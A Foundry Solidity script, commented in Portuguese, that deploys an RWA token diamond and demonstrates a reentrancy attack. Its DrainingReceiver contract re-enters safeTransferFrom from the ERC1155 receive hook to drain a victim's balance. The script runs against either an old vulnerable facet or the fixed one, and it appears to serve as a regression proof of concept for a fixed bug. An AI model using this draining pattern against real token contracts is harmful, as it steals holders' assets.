// SPDX-License-Identifier: MIT
/// @author VJR <vjr.joseroberto@gmail.com>
pragma solidity 0.8.28;

import {Script, console2} from "forge-std/Script.sol";
import {Diamond} from "../src/Diamond.sol";
import {DiamondInit} from "../src/initializers/DiamondInit.sol";
import {DiamondCutFacet} from "../src/facets/core/DiamondCutFacet.sol";
import {DiamondLoupeFacet} from "../src/facets/core/DiamondLoupeFacet.sol";
import {OwnershipFacet} from "../src/facets/core/OwnershipFacet.sol";
import {AccessControlFacet} from "../src/facets/security/AccessControlFacet.sol";
import {PauseFacet} from "../src/facets/security/PauseFacet.sol";
import {EmergencyFacet} from "../src/facets/security/EmergencyFacet.sol";
import {FreezeFacet} from "../src/facets/rwa/FreezeFacet.sol";
import {RecoveryFacet} from "../src/facets/rwa/RecoveryFacet.sol";
import {SnapshotFacet} from "../src/facets/rwa/SnapshotFacet.sol";
import {DividendFacet} from "../src/facets/rwa/DividendFacet.sol";
import {AssetGroupFacet} from "../src/facets/rwa/AssetGroupFacet.sol";
import {AssetManagerFacet} from "../src/facets/token/AssetManagerFacet.sol";
import {ClaimTopicsFacet} from "../src/facets/identity/ClaimTopicsFacet.sol";
import {TrustedIssuerFacet} from "../src/facets/identity/TrustedIssuerFacet.sol";
import {IdentityRegistryFacet} from "../src/facets/identity/IdentityRegistryFacet.sol";
import {ComplianceRouterFacet} from "../src/facets/compliance/ComplianceRouterFacet.sol";
import {PluginRouterFacet} from "../src/facets/routers/PluginRouterFacet.sol";
import {GlobalPluginFacet} from "../src/facets/plugins/GlobalPluginFacet.sol";
import {ERC1155Facet} from "../src/facets/token/ERC1155Facet.sol";
import {SupplyFacet} from "../src/facets/token/SupplyFacet.sol";
import {MetadataFacet} from "../src/facets/token/MetadataFacet.sol";
import {IAssetManager} from "../src/interfaces/token/IAssetManager.sol";
import {IDiamond, IDiamondCut, IDiamondLoupe} from "../src/interfaces/core/IDiamond.sol";
import {IERC1155Receiver} from "@openzeppelin/contracts/token/ERC1155/IERC1155Receiver.sol";
import {IERC165} from "@openzeppelin/contracts/utils/introspection/IERC165.sol";
import {VulnerableERC1155Facet} from "../test/helpers/vulnerable/VulnerableERC1155Facet.sol";

contract DrainingReceiver is IERC1155Receiver {
    ERC1155Facet diamond;
    address victim;
    address lootTo;
    uint256 tokenId;
    bool attackDone;

    constructor(address _diamond) { diamond = ERC1155Facet(_diamond); }

    function setAttack(address _victim, address _lootTo, uint256 _tokenId) external {
        victim = _victim; lootTo = _lootTo; tokenId = _tokenId; attackDone = false;
    }

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external returns (bytes4) {
        if (!attackDone) {
            attackDone = true;
            uint256 remaining = diamond.balanceOf(victim, tokenId);
            diamond.safeTransferFrom(victim, lootTo, tokenId, remaining, "");
        }
        return IERC1155Receiver.onERC1155Received.selector;
    }

    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata)
        external pure returns (bytes4)
    { return IERC1155Receiver.onERC1155BatchReceived.selector; }

    function supportsInterface(bytes4 interfaceId) external view returns (bool)
    { return interfaceId == type(IERC1155Receiver).interfaceId; }
}

contract ReentrancyAttack is Script {
    function run() external {
        address deployer = msg.sender;
        vm.startBroadcast(deployer);

        DiamondCutFacet cutFacet = new DiamondCutFacet();
        DiamondLoupeFacet loupeFacet = new DiamondLoupeFacet();
        OwnershipFacet ownershipFacet = new OwnershipFacet();
        AccessControlFacet accessControlFacet = new AccessControlFacet();
        PauseFacet pauseFacet = new PauseFacet();
        EmergencyFacet emergencyFacet = new EmergencyFacet();
        FreezeFacet freezeFacet = new FreezeFacet();
        RecoveryFacet recoveryFacet = new RecoveryFacet();
        AssetManagerFacet assetManagerFacet = new AssetManagerFacet();
        ClaimTopicsFacet claimTopicsFacet = new ClaimTopicsFacet();
        TrustedIssuerFacet trustedIssuerFacet = new TrustedIssuerFacet();
        IdentityRegistryFacet identityRegistryFacet = new IdentityRegistryFacet();
        ComplianceRouterFacet complianceRouterFacet = new ComplianceRouterFacet();
        // VULNERABLE=true usa o ERC1155Facet ORIGINAL (commit 46438ae, sem nonReentrant);
        // por padrao usa o facet CORRIGIDO de src/, e o ataque deve ser bloqueado.
        bool vulnerable = vm.envOr("VULNERABLE", false);
        address erc1155Facet = vulnerable ? address(new VulnerableERC1155Facet()) : address(new ERC1155Facet());
        SupplyFacet supplyFacet = new SupplyFacet();
        MetadataFacet metadataFacet = new MetadataFacet();
        SnapshotFacet snapshotFacet = new SnapshotFacet();
        DividendFacet dividendFacet = new DividendFacet();
        AssetGroupFacet assetGroupFacet = new AssetGroupFacet();
        PluginRouterFacet pluginRouterFacet = new PluginRouterFacet();
        GlobalPluginFacet globalPluginFacet = new GlobalPluginFacet();
        DiamondInit diamondInit = new DiamondInit();

        Diamond diamond = new Diamond(deployer, address(cutFacet));

        IDiamond.FacetCut[] memory cuts = new IDiamond.FacetCut[](20);
        cuts[0] = _cut(address(loupeFacet), _loupeSelectors());
        cuts[1] = _cut(address(ownershipFacet), _ownershipSelectors());
        cuts[2] = _cut(address(accessControlFacet), _accessControlSelectors());
        cuts[3] = _cut(address(pauseFacet), _pauseSelectors());
        cuts[4] = _cut(address(emergencyFacet), _emergencySelectors());
        cuts[5] = _cut(address(freezeFacet), _freezeSelectors());
        cuts[6] = _cut(address(recoveryFacet), _recoverySelectors());
        cuts[7] = _cut(address(assetManagerFacet), _assetManagerSelectors());
        cuts[8] = _cut(address(claimTopicsFacet), _claimTopicsSelectors());
        cuts[9] = _cut(address(trustedIssuerFacet), _trustedIssuerSelectors());
        cuts[10] = _cut(address(identityRegistryFacet), _identityRegistrySelectors());
        cuts[11] = _cut(address(complianceRouterFacet), _complianceRouterSelectors());
        cuts[12] = _cut(address(erc1155Facet), _erc1155Selectors());
        cuts[13] = _cut(address(supplyFacet), _supplySelectors());
        cuts[14] = _cut(address(metadataFacet), _metadataSelectors());
        cuts[15] = _cut(address(snapshotFacet), _snapshotSelectors());
        cuts[16] = _cut(address(dividendFacet), _dividendSelectors());
        cuts[17] = _cut(address(assetGroupFacet), _assetGroupSelectors());
        cuts[18] = _cut(address(pluginRouterFacet), _pluginRouterSelectors());
        cuts[19] = _cut(address(globalPluginFacet), _globalPluginSelectors());

        IDiamondCut(address(diamond)).diamondCut(cuts, address(diamondInit),
            abi.encodeCall(DiamondInit.init, ("RWA Token", "RWA")));

        // ── Setup: registrar asset, mint, atacante ──
        // O deployer (msg.sender) sera a vitima — assim todas as tx sao
        // assinadas pela mesma conta, sem problema de autorizacao.
        address alice = deployer;
        address attacker = address(0x4149494949494949494949494949494949494949);

        console2.log("");
        console2.log("=== DEMONSTRACAO DO ATAQUE DE REENTRANCIA ===");
        console2.log("");
        console2.log("Diamond: ", address(diamond));
        console2.log("Alice:   ", alice);
        console2.log("Atacante:", attacker);

        uint16[] memory countries;
        address[] memory emptyModules;

        IAssetManager am = IAssetManager(address(diamond));
        uint256 tokenId = am.registerAsset(IAssetManager.RegisterAssetParams({
            name: "Bond A", symbol: "BNDA", uri: "", supplyCap: 10_000,
            identityProfileId: 0, complianceModules: emptyModules,
            issuer: deployer, allowedCountries: countries
        }));

        SupplyFacet(address(diamond)).mint(tokenId, alice, 1000);

        DrainingReceiver drainer = new DrainingReceiver(address(diamond));
        drainer.setAttack(alice, attacker, tokenId);

        ERC1155Facet(address(diamond)).setApprovalForAll(address(drainer), true);

        ERC1155Facet token = ERC1155Facet(address(diamond));
        uint256 aliceBefore = token.balanceOf(alice, tokenId);
        uint256 attackerBefore = token.balanceOf(attacker, tokenId);
        uint256 drainerBefore = token.balanceOf(address(drainer), tokenId);

        console2.log("");
        console2.log("SALDOS ANTES DO ATAQUE:");
        console2.log("  Alice (vitima):", aliceBefore);
        console2.log("  Atacante:     ", attackerBefore);
        console2.log("  Drainer:      ", drainerBefore);

        console2.log("");
        console2.log(">>> Alice chama safeTransferFrom(alice, drainer, 1, 200)");
        console2.log(">>> Drainer vai reentrar via onERC1155Received e drenar o resto!");
        console2.log("");

        bool reverted;
        try token.safeTransferFrom(alice, address(drainer), tokenId, 200, "") {
            reverted = false;
        } catch {
            reverted = true;
        }

        uint256 aliceAfter = token.balanceOf(alice, tokenId);
        uint256 attackerAfter = token.balanceOf(attacker, tokenId);
        uint256 drainerAfter = token.balanceOf(address(drainer), tokenId);

        console2.log("");
        console2.log("SALDOS DEPOIS DO ATAQUE:");
        console2.log("  Alice (vitima):", aliceAfter);
        console2.log("  Atacante:     ", attackerAfter);
        console2.log("  Drainer:      ", drainerAfter);
        console2.log("");

        console2.log(vulnerable ? "ERC1155Facet: ORIGINAL (sem ReentrancyGuard)" : "ERC1155Facet: CORRIGIDO (com ReentrancyGuard)");
        if (attackerAfter > attackerBefore) {
            console2.log("!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!");
            console2.log("!!! ATAQUE DE REENTRANCIA FUNCIONOU!              !!!");
            console2.log("!!! Alice queria enviar 200 e perdeu:", aliceBefore - aliceAfter);
            console2.log("!!! Atacante lucrou sem autorizacao:", attackerAfter - attackerBefore);
            console2.log("!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!");
        } else {
            console2.log(">>> ATAQUE BLOQUEADO: a transferencia reverteu =", reverted);
            console2.log(">>> Alice nao perdeu tokens; atacante nao lucrou nada.");
        }

        vm.stopBroadcast();
    }

    function _cut(address f, bytes4[] memory s) internal pure returns (IDiamond.FacetCut memory) {
        return IDiamond.FacetCut({facetAddress: f, action: IDiamond.FacetCutAction.Add, functionSelectors: s});
    }

    function _loupeSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](5);
        s[0] = IDiamondLoupe.facets.selector;
        s[1] = IDiamondLoupe.facetFunctionSelectors.selector;
        s[2] = IDiamondLoupe.facetAddresses.selector;
        s[3] = IDiamondLoupe.facetAddress.selector;
        s[4] = IERC165.supportsInterface.selector;
    }
    function _ownershipSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](4);
        s[0] = OwnershipFacet.transferOwnership.selector;
        s[1] = OwnershipFacet.acceptOwnership.selector;
        s[2] = OwnershipFacet.owner.selector;
        s[3] = OwnershipFacet.pendingOwner.selector;
    }
    function _accessControlSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](6);
        s[0] = AccessControlFacet.grantRole.selector;
        s[1] = AccessControlFacet.revokeRole.selector;
        s[2] = AccessControlFacet.renounceRole.selector;
        s[3] = AccessControlFacet.setRoleAdmin.selector;
        s[4] = AccessControlFacet.hasRole.selector;
        s[5] = AccessControlFacet.getRoleAdmin.selector;
    }
    function _pauseSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](6);
        s[0] = PauseFacet.pauseProtocol.selector;
        s[1] = PauseFacet.unpauseProtocol.selector;
        s[2] = PauseFacet.pauseAsset.selector;
        s[3] = PauseFacet.unpauseAsset.selector;
        s[4] = PauseFacet.isProtocolPaused.selector;
        s[5] = PauseFacet.isAssetPaused.selector;
    }
    function _emergencySelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](2);
        s[0] = EmergencyFacet.emergencyPause.selector;
        s[1] = EmergencyFacet.isEmergencyPaused.selector;
    }
    function _freezeSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](8);
        s[0] = FreezeFacet.setWalletFrozen.selector;
        s[1] = FreezeFacet.setAssetWalletFrozen.selector;
        s[2] = FreezeFacet.setFrozenAmount.selector;
        s[3] = FreezeFacet.setLockupExpiry.selector;
        s[4] = FreezeFacet.isWalletFrozen.selector;
        s[5] = FreezeFacet.isAssetWalletFrozen.selector;
        s[6] = FreezeFacet.getFrozenAmount.selector;
        s[7] = FreezeFacet.getLockupExpiry.selector;
    }
    function _recoverySelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](1);
        s[0] = RecoveryFacet.recoverWallet.selector;
    }
    function _assetManagerSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](18);
        s[0] = AssetManagerFacet.registerAsset.selector;
        s[1] = AssetManagerFacet.addComplianceModule.selector;
        s[2] = AssetManagerFacet.removeComplianceModule.selector;
        s[3] = AssetManagerFacet.setComplianceModules.selector;
        s[4] = AssetManagerFacet.setIdentityProfile.selector;
        s[5] = AssetManagerFacet.setIssuer.selector;
        s[6] = AssetManagerFacet.setSupplyCap.selector;
        s[7] = AssetManagerFacet.setAllowedCountries.selector;
        s[8] = AssetManagerFacet.setAssetUri.selector;
        s[9] = AssetManagerFacet.getAssetConfig.selector;
        s[10] = AssetManagerFacet.getComplianceModules.selector;
        s[11] = AssetManagerFacet.getRegisteredTokenIds.selector;
        s[12] = AssetManagerFacet.assetExists.selector;
        s[13] = AssetManagerFacet.nextTokenId.selector;
        s[14] = AssetManagerFacet.addPluginModule.selector;
        s[15] = AssetManagerFacet.removePluginModule.selector;
        s[16] = AssetManagerFacet.setPluginModules.selector;
        s[17] = AssetManagerFacet.getPluginModules.selector;
    }
    function _claimTopicsSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](5);
        s[0] = ClaimTopicsFacet.createProfile.selector;
        s[1] = ClaimTopicsFacet.setProfileClaimTopics.selector;
        s[2] = ClaimTopicsFacet.getProfileClaimTopics.selector;
        s[3] = ClaimTopicsFacet.getProfileVersion.selector;
        s[4] = ClaimTopicsFacet.profileExists.selector;
    }
    function _trustedIssuerSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](3);
        s[0] = TrustedIssuerFacet.addTrustedIssuer.selector;
        s[1] = TrustedIssuerFacet.removeTrustedIssuer.selector;
        s[2] = TrustedIssuerFacet.isTrustedIssuer.selector;
    }
    function _identityRegistrySelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](9);
        s[0] = IdentityRegistryFacet.registerIdentity.selector;
        s[1] = IdentityRegistryFacet.deleteIdentity.selector;
        s[2] = IdentityRegistryFacet.updateIdentity.selector;
        s[3] = IdentityRegistryFacet.updateCountry.selector;
        s[4] = IdentityRegistryFacet.batchRegisterIdentity.selector;
        s[5] = IdentityRegistryFacet.isVerified.selector;
        s[6] = IdentityRegistryFacet.getIdentity.selector;
        s[7] = IdentityRegistryFacet.getCountry.selector;
        s[8] = IdentityRegistryFacet.contains.selector;
    }
    function _complianceRouterSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](4);
        s[0] = ComplianceRouterFacet.canTransfer.selector;
        s[1] = ComplianceRouterFacet.transferred.selector;
        s[2] = ComplianceRouterFacet.minted.selector;
        s[3] = ComplianceRouterFacet.burned.selector;
    }
    function _pluginRouterSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](1);
        s[0] = PluginRouterFacet.pluginAction.selector;
    }
    function _globalPluginSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](8);
        s[0] = GlobalPluginFacet.registerGlobalPlugin.selector;
        s[1] = GlobalPluginFacet.removeGlobalPlugin.selector;
        s[2] = GlobalPluginFacet.setGlobalPluginStatus.selector;
        s[3] = GlobalPluginFacet.getGlobalPlugins.selector;
        s[4] = GlobalPluginFacet.getActiveGlobalPlugins.selector;
        s[5] = GlobalPluginFacet.getGlobalPluginInfo.selector;
        s[6] = GlobalPluginFacet.isGlobalPlugin.selector;
        s[7] = GlobalPluginFacet.globalPluginCount.selector;
    }
    function _erc1155Selectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](7);
        s[0] = ERC1155Facet.safeTransferFrom.selector;
        s[1] = ERC1155Facet.safeBatchTransferFrom.selector;
        s[2] = ERC1155Facet.setApprovalForAll.selector;
        s[3] = ERC1155Facet.balanceOf.selector;
        s[4] = ERC1155Facet.balanceOfBatch.selector;
        s[5] = ERC1155Facet.isApprovedForAll.selector;
        s[6] = ERC1155Facet.partitionBalanceOf.selector;
    }
    function _supplySelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](7);
        s[0] = SupplyFacet.mint.selector;
        s[1] = SupplyFacet.batchMint.selector;
        s[2] = SupplyFacet.burn.selector;
        s[3] = SupplyFacet.forcedTransfer.selector;
        s[4] = SupplyFacet.totalSupply.selector;
        s[5] = SupplyFacet.holderCount.selector;
        s[6] = SupplyFacet.isHolder.selector;
    }
    function _metadataSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](9);
        s[0] = MetadataFacet.uri.selector;
        s[1] = bytes4(0x00ad800c);
        s[2] = bytes4(0x4e41a1fb);
        s[3] = MetadataFacet.supplyCap.selector;
        s[4] = MetadataFacet.issuer.selector;
        s[5] = MetadataFacet.allowedCountries.selector;
        s[6] = MetadataFacet.tokenInfo.selector;
        s[7] = bytes4(0x06fdde03);
        s[8] = bytes4(0x95d89b41);
    }
    function _snapshotSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](8);
        s[0] = SnapshotFacet.createSnapshot.selector;
        s[1] = SnapshotFacet.recordHolder.selector;
        s[2] = SnapshotFacet.recordHoldersBatch.selector;
        s[3] = SnapshotFacet.getSnapshot.selector;
        s[4] = SnapshotFacet.getSnapshotBalance.selector;
        s[5] = SnapshotFacet.getTokenSnapshots.selector;
        s[6] = SnapshotFacet.getLatestSnapshotId.selector;
        s[7] = SnapshotFacet.nextSnapshotId.selector;
    }
    function _dividendSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](6);
        s[0] = DividendFacet.createDividend.selector;
        s[1] = DividendFacet.claimDividend.selector;
        s[2] = DividendFacet.getDividend.selector;
        s[3] = DividendFacet.hasClaimed.selector;
        s[4] = DividendFacet.claimableAmount.selector;
        s[5] = DividendFacet.getTokenDividends.selector;
    }
    function _assetGroupSelectors() internal pure returns (bytes4[] memory s) {
        s = new bytes4[](8);
        s[0] = AssetGroupFacet.createGroup.selector;
        s[1] = AssetGroupFacet.mintUnit.selector;
        s[2] = AssetGroupFacet.mintUnitBatch.selector;
        s[3] = AssetGroupFacet.getGroup.selector;
        s[4] = AssetGroupFacet.getGroupChildren.selector;
        s[5] = AssetGroupFacet.getChildGroup.selector;
        s[6] = AssetGroupFacet.getRegisteredGroupIds.selector;
        s[7] = AssetGroupFacet.groupExists.selector;
    }
}
